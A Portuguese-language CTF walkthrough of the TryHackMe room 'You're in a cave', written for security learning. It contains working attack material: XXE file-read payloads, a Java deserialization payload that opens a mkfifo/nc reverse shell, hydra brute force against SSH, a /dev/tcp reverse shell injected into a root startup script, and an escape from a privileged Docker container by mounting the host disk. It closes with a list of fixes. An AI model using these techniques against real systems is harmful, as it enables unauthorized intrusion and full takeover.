> Este writeup está disponível em dois idiomas: [English](writeup-en.md) | **Português (Brasil)**

# You're in a cave (TryHackMe)

Writeup da room [You're in a cave](https://tryhackme.com/room/inacave), do acesso web até o disco do host. Senhas, flags e respostas estão como `[REDACTED]`.

O IP da máquina muda ao longo do texto porque precisei reiniciar a room algumas vezes. Troque pelo seu. `SEU_IP` é o IP da sua VPN (`ip a show tun0`).

## Resumo

| Etapa | O que permitiu passar |
|---|---|
| Web → `cave` | XXE e desserialização insegura em Java |
| `cave` → `door` | Senha previsível, gerada a partir de um regex |
| `door` → `skeleton` | Chave privada exposta por HTTP, com a senha em um `.txt`, e o item do `oldman.gpg` na variável `INVENTORY` |
| `skeleton` → root do container | `start.sh` roda como root, mas pertence ao `skeleton` |
| Container → disco do host | Container privilegiado |

## Índice

1. [Reconhecimento](#1-reconhecimento)
2. [XXE no action.php](#2-xxe-no-actionphp)
3. [A porta 3333](#3-a-porta-3333)
4. [Reverse shell como cave](#4-reverse-shell-como-cave)
5. [De cave para door](#5-de-cave-para-door)
6. [A senha escondida no info.txt](#6-a-senha-escondida-no-infotxt)
7. [Procurando a chave privada](#7-procurando-a-chave-privada)
8. [Abrindo o oldman.gpg](#8-abrindo-o-oldmangpg)
9. [Derrotando o esqueleto](#9-derrotando-o-esqueleto)
10. [De skeleton para root](#10-de-skeleton-para-root)
11. [Saindo do container](#11-saindo-do-container)
12. [Correções](#12-correções)

## 1. Reconhecimento

Começamos com o RustScan:

![Resultado do RustScan](../images/01-rustscan.png)

```text
PORT     STATE SERVICE      REASON
80/tcp   open  http         syn-ack ttl 62
2222/tcp open  EtherNetIP-1 syn-ack ttl 62
3333/tcp open  dec-notes    syn-ack ttl 62
```

Abrindo cada porta no navegador:

![Porta 80, com uma caixa de texto](../images/02-porta-80.png)
![Porta 2222, sem página](../images/03-porta-2222.png)
![Porta 3333, com uma mensagem](../images/04-porta-3333.png)

A 80 tem uma caixa de input. A 3333 responde com uma mensagem:

```text
You find yourself in a cave, what do you do?
Nothing happens
```

A 2222 é SSH, e sem credencial ela fica para depois.

Na porta 80, rodei o gobuster e ele achou estes caminhos:

```text
search               (Status: 200) [Size: 197]
attack               (Status: 200) [Size: 181]
lamp                 (Status: 200) [Size: 261]
matches              (Status: 200) [Size: 249]
walk                 (Status: 200) [Size: 161]
```

Parecem ações de um RPG de texto. Só que, ao digitar qualquer uma delas na caixa da página, somos redirecionados para `/action.php` com um erro 400:

![Erro 400 no action.php](../images/05-action-400.png)

Daqui dá para seguir por dois caminhos: olhar a requisição no Burp ou conversar com a 3333 pelo netcat. Os dois são importantes para entender a room.

## 2. XXE no action.php

Capturei a requisição da porta 80 no Burp e mandei para o Repeater:

```http
POST /action.php HTTP/1.1
Host: 10.66.154.81
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Content-Type: application/x-www-form-urlencoded

action=walk
```

Como o `action.php` recusava o formato normal do formulário, resolvi testar XML, usando os payloads de [XXE do PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection). Apaguei o `action=walk` e coloquei o teste básico no corpo:

```xml
<!--?xml version="1.0" ?-->
<!DOCTYPE replace [<!ENTITY example "Doe"> ]>
<userInfo>
  <firstName>John</firstName>
  <lastName>&example;</lastName>
</userInfo>
```

![O servidor aceita o XML e responde 200](../images/06-xxe-teste.png)

O 400 virou 200, então o servidor está processando XML. O próximo teste é ler um arquivo:

```xml
<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>
```

O `/etc/passwd` voltou na resposta, com esta linha no meio:

```text
cave:x:1000:1000:,,,:/home/cave:/bin/bash
```

Temos leitura de arquivos e um usuário. Falta saber qual arquivo vale a pena ler.

## 3. A porta 3333

O nmap não identificou esse serviço, então conectei manualmente e usei as palavras que o gobuster achou:

```bash
nc IP_DA_MAQUINA 3333
```

![Comandos walk, attack e lamp na porta 3333](../images/07-netcat-comandos.png)

O `lamp` devolve uma lista de arquivos, e um deles é `RPG.java`. Com o XXE, dá para ler o código. A lista não mostra a pasta, mas o arquivo fica em `/home/cave/src`, o mesmo caminho que aparece depois no `ps` da seção 10:

```xml
<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:////home/cave/src/RPG.java'>]><root>&test;</root>
```

![Código do RPG.java na resposta do Burp](../images/08-rpg-java.png)

A parte que interessa está no `main`:

```java
String s = scanner.nextLine();
URL url = new URL("http://cave.thm/" + s);
URLConnection con = url.openConnection();
InputStream in = con.getInputStream();
// ...
string = string.replace("\n", "").replace("\r", "").replace(" ", "");
Action action = (Action) Serialize.fromString(string);
action.action();
serverPrintOut.println(action.output);
```

O serviço faz um GET em `http://cave.thm/<input>`, pega a resposta e desserializa como `Action`. O `action()` roda `/bin/sh -c "echo \"<command>\""`. Se eu controlar o `command`, tenho execução de comando.

Quem me deixa controlar a resposta é o `action.php`, que devolve o conteúdo do XML que recebe. Então faço a 3333 buscar `action.php?<xml>MEU_OBJETO</xml>`.

## 4. Reverse shell como cave

Usei o próprio `RPG.java` para gerar o Base64 de um `Action` com a reverse shell. O `main` ficou assim:

```java
String ip = "SEU_IP"; // ip a show tun0
String cmd = "trying\";rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc "
        + ip + " 1234 >/tmp/f;echo \"";

String str = Serialize.toString(new Action("abc", cmd));
System.out.println(str);
```

As aspas no começo e no fim do `cmd` fecham e reabrem as do `echo`, para o que está no meio rodar como comando. Compilei com JDK 8, porque o serviço usa a 1.8.0_251. O JDoodle também serve.

Mandar o Base64 cru não funciona, e a resposta é só `Nothing happens`. O `+` do Base64 é lido como espaço no URL-decode, e depois o `.replace(" ", "")` apaga esse espaço, o que corrompe o objeto. A solução é percent-encodar antes: o `%2B` só vira `+` na decodificação e chega inteiro. O mesmo vale para `/` (`%2F`) e `=` (`%3D`).

Para não fazer isso na mão toda vez, escrevi um script:

```python
b64 = input("Base64: ").strip()
enc = b64.replace("+", "%2B").replace("/", "%2F").replace("=", "%3D")
print("action.php?<xml>" + enc + "</xml>")
```

![O script recebe o Base64 e devolve a linha pronta](../images/09-payload-encode.png)

Os dois arquivos estão em [`code/`](../code/). A base do `RPG.java` é do autor da room. A versão com o IP configurável e o `arrumar.py` são meus.

Com o listener aberto na 1234, conectei na 3333 e colei a linha:

![Listener aguardando na porta 1234](../images/10-listener.png)
![Reverse shell recebida](../images/11-reverse-shell.png)

Estamos dentro como `cave`.

## 5. De cave para door

Na `/home` há três usuários: `cave`, `door` e `skeleton`.

![Usuários em /home](../images/12-home.png)

O `info.txt` do `cave` é a primeira flag, e ela também é a dica para o próximo usuário: um regex que descreve a senha da porta.

![Primeira flag](../images/13-flag-01.png)

Se a senha segue um regex, dá para gerar todas as possibilidades. Usei o [exrex](https://github.com/asciimoo/exrex), ferramenta que conheci [neste artigo](https://www.sjoerdlangkemper.nl/2017/05/10/generating-password-list-with-regexes/):

```bash
python3 exrex.py -o passwords.txt '[REDACTED]'
```

![Gerando a wordlist com o exrex](../images/14-exrex.png)

Deu uma lista de 1296 senhas, pequena o bastante para testar no SSH da 2222:

```bash
hydra -l door -P passwords.txt IP_DA_MAQUINA ssh -s 2222 -t 60 -I
```

![Senha do door encontrada pelo hydra](../images/15-hydra.png)

Essa senha já permitia entrar por SSH, que é o caminho mais estável e o que acabei usando mais adiante. Aqui eu continuei na reverse shell que estava aberta e troquei de usuário com `su`. Para isso, precisei antes de um terminal de verdade:

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
```

![Shell com TTY](../images/16-tty.png)
![Entrando como door](../images/17-su-door.png)

## 6. A senha escondida no info.txt

Na home do `door` há três arquivos:

```console
door@cave:~$ ls
info.txt  oldman.gpg  skeleton
door@cave:~$ ./skeleton
You cannot defeat the skeleton with your current items, your inventory is empty.
door@cave:~$ cat info.txt
After using your brute force against the door you broke it!
You can see that the cave has only one way, in your right you see an old man speaking in charades and in front of you there's a fully armed skeleton.
It looks like the skeleton doesn't want to let anyone pass through.
```

Se há um `.gpg`, em algum lugar tem que haver uma chave ou uma senha. O único arquivo de texto da pasta é o `info.txt`, então comecei por ele, desta vez com `cat -v`, que mostra os caracteres de controle:

![O cat -v revela uma linha a mais](../images/18-cat-v.png)

Apareceu uma linha que o `cat` normal não mostrava, com a senha da chave privada. No final dela existe um `^[[A`, a sequência que sobe o cursor do terminal. A frase seguinte é escrita por cima da senha, e por isso ela some da tela.

Outros dois comandos ajudam a desconfiar de um arquivo assim: `file`, que avisa quando há sequências de escape, e `wc -c`, para comparar o tamanho com o texto visível.

## 7. Procurando a chave privada

Já temos a senha, falta a chave. Primeiro conferi se ela estava com o próprio `door` e o que o `oldman.gpg` dizia sobre si mesmo:

```console
door@cave:~$ gpg --list-secret-keys
gpg: directory '/home/door/.gnupg' created
gpg: keybox '/home/door/.gnupg/pubring.kbx' created
gpg: /home/door/.gnupg/trustdb.gpg: trustdb created
door@cave:~$ gpg --list-packets oldman.gpg
gpg: encrypted with RSA key, ID D5A213D292A0A259
gpg: decryption failed: No secret key
# off=0 ctb=85 tag=1 hlen=3 plen=396
:pubkey enc packet: version 3, algo 1, keyid D5A213D292A0A259
        data: [3071 bits]
```

O gpg criou o chaveiro naquela hora, então o `door` nunca tinha usado GPG. E o `pubkey enc packet` mostra que o arquivo foi cifrado com chave pública, ou seja, só abre com a chave privada de ID `D5A213D292A0A259`.

Procurei arquivos com cara de chave e não veio nada útil. A chave podia estar em um lugar que o `door` não lê, então listei justamente esses diretórios:

```console
door@cave:~$ find / -type d ! -readable -not -path "/proc/*" -not -path "/sys/*" 2>/dev/null
/etc/ssl/private
/run/sudo
/root
/home/cave/.cache
/home/cave/.local/share
/home/skeleton
/var/cache/apt/archives/partial
/var/cache/ldconfig
/var/cache/private
/var/log/apache2
/var/log/private
/var/lib/apt/lists/partial
/var/lib/php/sessions
/var/lib/private
/var/www/adventurer
```

Quase tudo aí é padrão do Linux. Tirando as homes, sobra `/var/www/adventurer`.

```console
door@cave:/var/www$ ls -la /var/www; ps aux | grep -i apache
drwxr-x--- 2 root www-data 4096 Aug 26  2020 adventurer
drwxr-xr-x 1 root root     4096 Aug 27  2020 html
root        48  0.0  0.9 195800 19236 ?        Ss   17:05   0:00 /usr/sbin/apache2 -k start
www-data    56  0.0  0.4 196056  8368 ?        S    17:05   0:00 /usr/sbin/apache2 -k start
```

O grupo `www-data` pode ler a pasta, e é com esse usuário que o Apache atende as requisições. O `door` não consegue abrir, mas talvez o site entregue.

A pasta fica ao lado da `html`, e não dentro dela, o que sugere um virtual host separado. O `RPG.java` já usava o domínio `cave.thm`, então tentei `adventurer.cave.thm`. No Kali:

```bash
echo "IP_DA_MAQUINA cave.thm adventurer.cave.thm" | sudo tee -a /etc/hosts
```

![Listagem de diretório com adventurer.priv](../images/19-index-adventurer.png)

O Apache está com listagem de diretório habilitada, e a chave está ali para qualquer um baixar:

```bash
wget http://adventurer.cave.thm/adventurer.priv
```

## 8. Abrindo o oldman.gpg

Antes de importar, comparei o ID da chave com o do arquivo:

```console
$ gpg --list-packets adventurer.priv | grep -i keyid
        keyid: FFF6C0EECD850FDC
:signature packet: algo 1, keyid FFF6C0EECD850FDC
        keyid: D5A213D292A0A259
:signature packet: algo 1, keyid FFF6C0EECD850FDC
```

O segundo ID é o que o `oldman.gpg` pede. É a chave certa.

Preferi trazer o `oldman.gpg` para o Kali em vez de levar a chave para o alvo. O arquivo é pequeno, o `door` tem SSH, e o gpg costuma dar problema para pedir senha em shell limitada.

```console
$ scp -P 2222 door@cave.thm:oldman.gpg .
$ gpg --import adventurer.priv
gpg: key FFF6C0EECD850FDC: public key "adventurer <adventurer@cave.com>" imported
gpg: key FFF6C0EECD850FDC: secret key imported
$ gpg --decrypt oldman.gpg
gpg: encrypted with rsa3072 key, ID D5A213D292A0A259, created 2020-08-26
      "adventurer <adventurer@cave.com>"
gpg: Note: secret key D5A213D292A0A259 expired at Fri 26 Aug 2022 07:07:51 PM EDT
IT'S DANGEROUS TO GO ALONE! TAKE THIS [REDACTED]
```

A senha é a que estava escondida no `info.txt`. O aviso de chave expirada não impede de decifrar.

## 9. Derrotando o esqueleto

Temos um item, mas como entregar um item para um programa? O binário não deixa ler, só executar. A pista que ele dá é a mensagem de inventário vazio.

Só que eu já tinha pegado um item nesta room: a lâmpada. Pelo `RPG.java`, cada ação é um objeto em Base64 servido na porta 80, então abri o `lamp` para ver o que "pegar" faz:

```console
$ curl -s http://cave.thm/lamp | tr -d '\r\n ' | base64 -d | strings
Action
commandt
Ljava/lang/String;L
nameq
outputq
aYou grab a lamp, and it gives enough light to search around
`ls;export INVENTORY=lamp:$INVENTORY`t
lampt
```

O inventário é a variável de ambiente `INVENTORY`. O `ls` explica a lista de arquivos que apareceu lá no começo. Já o `export` roda entre crases, em uma subshell que termina logo depois, então a lâmpada nunca ficou guardada.

Voltando ao `door`, basta fazer o `export` na mesma shell que vai executar o programa:

```console
door@cave:~$ export INVENTORY=[REDACTED]; ./skeleton
skeleton:[REDACTED]
door@cave:~$ su skeleton
```

## 10. De skeleton para root

```console
skeleton@cave:~$ cat info.txt
After successfully defeating the skeleton with the [REDACTED] you went forward.
In front of you there's a big opening and after it there's a huge tree that seems magical, you can feel the freedom!
But although you can see it, you can't go to it because there's an invisible wall that keeps you from getting to the root of the tree.
skeleton@cave:~$ sudo -l
User skeleton may run the following commands on localhost:
    (root) NOPASSWD: /bin/kill
```

O `kill` não abre shell nem escreve em arquivo. Ele só ajuda se eu derrubar algo que volte a rodar como root, e se eu puder alterar esse algo antes.

Nessa hora meu terminal caiu, e a 3333 parou de responder porque ainda estava presa na reverse shell antiga. Passei a entrar direto por SSH:

```bash
ssh -p 2222 skeleton@cave.thm
```

### O que derrubar

```console
skeleton@cave:~$ ps -ef --forest
UID        PID  PPID  C STIME TTY          TIME CMD
root         1     0  0 17:04 pts/0    00:00:00 /bin/bash /root/start.sh
root        21     1  0 17:05 ?        00:00:00 sshd: /usr/sbin/sshd [listener] 0 of 10-100 startups
root        48     1  0 17:05 ?        00:00:00 /usr/sbin/apache2 -k start
root        63     1  0 17:05 pts/0    00:00:00 su - cave -c cd /home/cave/src; ./run.sh
cave        77    66  0 17:05 ?        00:00:06          \_ java -cp .:commons-io-2.7.jar RPG
```

(saída resumida)

O PID 1 deveria ser um `systemd`, e aqui é um script. A lista de processos também é minúscula. Tudo indica um container, e nele, se o PID 1 termina, o container para. Se estiver configurado para reiniciar, o `/root/start.sh` roda de novo como root.

### O que alterar

```console
skeleton@cave:~$ find / -writable ! -type l -not -path "/proc/*" -not -path "/sys/*" -not -path "/dev/*" -not -path "/home/skeleton*" 2>/dev/null
/run/lock
/tmp
/var/tmp
/var/lib/php/sessions
/opt/link
skeleton@cave:~$ ls -l /opt/link
lrwxrwxrwx 1 skeleton skeleton 16 Aug 27  2020 startcon -> ../root/start.sh
```

O `/opt/link` não é padrão, e o link lá dentro cita o mesmo `start.sh` do PID 1. A partir de `/opt/link`, o caminho relativo cai em `/opt/root/start.sh`, então o link não chega ao arquivo certo. Mas o nome já basta para testar direto:

```console
skeleton@cave:/opt/link$ ls -ld /root; ls -l /root/start.sh
drwx--x--x 1 root root 4096 Aug 28  2020 /root
-rwxrwx--- 1 skeleton skeleton 107 Aug 25  2020 /root/start.sh
```

Não consigo listar o `/root`, mas o `x` me deixa atravessar a pasta e abrir um arquivo cujo nome eu conheça. E o dono do `start.sh` é o `skeleton`. O root executa um script que eu posso editar.

```console
skeleton@cave:/opt/link$ cp /root/start.sh ~/start.sh.bak; cat -v /root/start.sh
#!/bin/bash

service ssh start
service apache2 start
su - cave -c "cd /home/cave/src; ./run.sh"

/bin/bash
```

O `su` inicia o servidor da 3333, que fica rodando para sempre. Qualquer coisa depois dele não executaria, então a reverse shell precisa entrar antes, com `&` para não travar o resto:

```bash
sed '5i bash -c "bash -i >& /dev/tcp/SEU_IP/4444 0>&1" &' ~/start.sh.bak > /root/start.sh; cat -v /root/start.sh
```

Usei o backup como origem porque o `sed -i` precisa criar um arquivo temporário na mesma pasta, e no `/root` eu não tenho escrita.

### Forçando o reinício

Com `nc -lvnp 4444` aberto no Kali, tentei o caminho direto:

```bash
sudo /bin/kill 1
```

Esperei uns 5 minutos e nada, nem o SSH caiu. O kernel protege o PID 1: um sinal enviado de dentro do container é descartado se o processo não tiver tratamento para ele.

Como não dava para matar o script, tentei fazer ele terminar. Ele estava parado esperando o `su`, que é um processo comum:

```console
skeleton@cave:/opt/link$ sudo /bin/kill -9 $(pgrep -o -f "su - cave")
Connection to cave.thm closed by remote host.
```

A conexão caiu na hora. Isso pede uma explicação, porque o script original ainda tem um `/bin/bash` depois do `su`. O PID 1 estava em um terminal (`pts/0`), então esse bash deveria abrir e segurar o container de pé.

O que mudou foi a minha edição. O bash não carrega o script inteiro na memória: ele lê aos poucos e guarda a posição em que parou. Enquanto ele esperava o `su`, eu escrevi por cima do mesmo arquivo, que passou de 107 para 165 bytes. Quando o `su` morreu, o bash voltou para a posição antiga, que agora caía no meio da linha da reverse shell. Dali em diante as aspas não fecham mais, e o script termina com erro de sintaxe antes de chegar ao `/bin/bash`:

```text
start.sh: line 7: unexpected EOF while looking for matching `"'
```

Esse erro vem de uma reprodução local com os mesmos arquivos. Sem a edição, o mesmo teste para no `/bin/bash` e continua vivo, e seria preciso derrubar esse bash também.

Com o fim do PID 1, o container parou, reiniciou e leu o `start.sh` novo desde o começo. A shell chegou no Kali:

```console
$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [SEU_IP] from (UNKNOWN) [10.66.178.22] 48864
root@cave:/#
```

A flag desta etapa está em `/root/info.txt`: `[REDACTED]`.

## 11. Saindo do container

O texto da flag avisa que ainda não acabou: *"you still feel ... contained, inside this cave"*. Para confirmar o container e ver o que esse root pode fazer:

```console
root@cave:~# cat /proc/1/cgroup; grep CapEff /proc/self/status
12:hugetlb:/docker/6c1115081ba4f0c04a9d2c8e883e327e7c07a9ce193732a9c331d68fca68a02b
11:blkio:/docker/6c1115081ba4f0c04a9d2c8e883e327e7c07a9ce193732a9c331d68fca68a02b
...
CapEff: 0000003fffffffff
```

É Docker, e com todas as capabilities ligadas. O padrão do Docker seria `00000000a80425fb`. Isso é típico de container privilegiado, que também enxerga os discos do host:

```console
root@cave:~# cat /proc/partitions; ls -l /dev/xvd*
major minor  #blocks  name
 202      112    1048576 xvdh
 202        0   10485760 xvda
 202        1       1024 xvda1
 202        2   10482688 xvda2
brw-rw---- 1 root disk 202,   0 Dec 29 20:49 /dev/xvda
brw-rw---- 1 root disk 202,   1 Dec 29 20:49 /dev/xvda1
brw-rw---- 1 root disk 202,   2 Dec 29 20:49 /dev/xvda2
brw-rw---- 1 root disk 202, 112 Dec 29 20:49 /dev/xvdh
```

A `xvda2` tem 10 GB e ocupa quase o disco todo, então é onde deve estar o sistema. Montei e comparei o nome das duas máquinas:

```console
root@cave:~# mkdir -p /mnt/host; mount /dev/xvda2 /mnt/host
root@cave:~# cat /etc/hostname /mnt/host/etc/hostname
cave
outside
root@cave:~# ls /mnt/host/root
info.txt
snap
```

O host se chama `outside`. A última flag está em `/mnt/host/root/info.txt`: `[REDACTED]`.

Com isso tenho acesso de root ao disco do host, mas não uma shell nele. Um `chroot /mnt/host /bin/bash` trocaria a raiz do meu processo pela do host, e eu usaria os arquivos e programas de lá. Mesmo assim, o processo continuaria nos namespaces do container, com os processos e a rede dele. Uma shell no host precisa de um processo criado do lado de fora. O writeup do termack chega à shell por outro caminho, abusando do `release_agent` dos cgroups.

## 12. Correções

- Desabilitar entidades externas no parser XML do `action.php`.
- Não desserializar objetos vindos de fora nem montar comandos de shell com o conteúdo deles.
- Usar senhas aleatórias e limitar tentativas no SSH.
- Tirar a chave privada da pasta do Apache e desligar a listagem de diretório.
- Deixar o `start.sh` com dono root e sem escrita para outros usuários.
- Remover a regra de `sudo` do `/bin/kill`.
- Rodar o container sem `--privileged`.

## Referências

- [Writeup do termack](https://termack.github.io/thm_writeups/inacave.html), que usei como apoio a partir do usuário `door`
- [PayloadsAllTheThings: XXE Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)
- [Generating password lists with regexes](https://www.sjoerdlangkemper.nl/2017/05/10/generating-password-list-with-regexes/)
